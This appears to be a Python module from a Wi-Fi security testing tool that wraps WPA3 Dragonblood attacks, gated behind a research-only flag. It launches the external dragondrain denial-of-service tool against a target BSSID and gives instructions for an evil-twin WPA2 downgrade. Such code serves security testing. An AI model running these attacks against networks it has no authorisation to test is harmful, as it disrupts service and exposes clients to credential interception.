"""WPA3 Dragonblood research-mode wrappers."""

from __future__ import annotations

import shutil
import subprocess
from dataclasses import dataclass
from typing import Callable, Optional


CVES = {
    "CVE-2019-9494": "SAE side-channel timing/cache attack class.",
    "CVE-2019-9496": "SAE/Dragonfly downgrade and implementation issue class.",
}


@dataclass
class DragonbloodResult:
    test: str
    status: str
    details: str


class DragonbloodTester:
    def __init__(self, interface: str, bssid: str, research_only: bool = False):
        if not research_only:
            raise ValueError("Dragonblood tests require --research-only acknowledgement.")
        self.interface = interface
        self.bssid = bssid

    def side_channel_info(self) -> dict:
        return dict(CVES)

    def dragondrain_dos(self, on_output: Optional[Callable[[str], None]] = None) -> DragonbloodResult:
        if not shutil.which("dragondrain"):
            return DragonbloodResult("dragondrain", "skipped", "dragondrain binary not found")
        proc = subprocess.Popen(
            ["dragondrain", "-i", self.interface, "-t", self.bssid],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
        )
        lines = []
        for line in proc.stdout or []:
            line = line.rstrip()
            lines.append(line)
            if on_output:
                on_output(line)
        proc.wait()
        return DragonbloodResult("dragondrain", "complete", "\n".join(lines[-20:]))

    def downgrade_note(self) -> DragonbloodResult:
        return DragonbloodResult(
            "downgrade",
            "manual",
            "Start a WPA2-only Evil Twin with the same SSID/BSSID profile and observe whether WPA3 clients fall back.",
        )
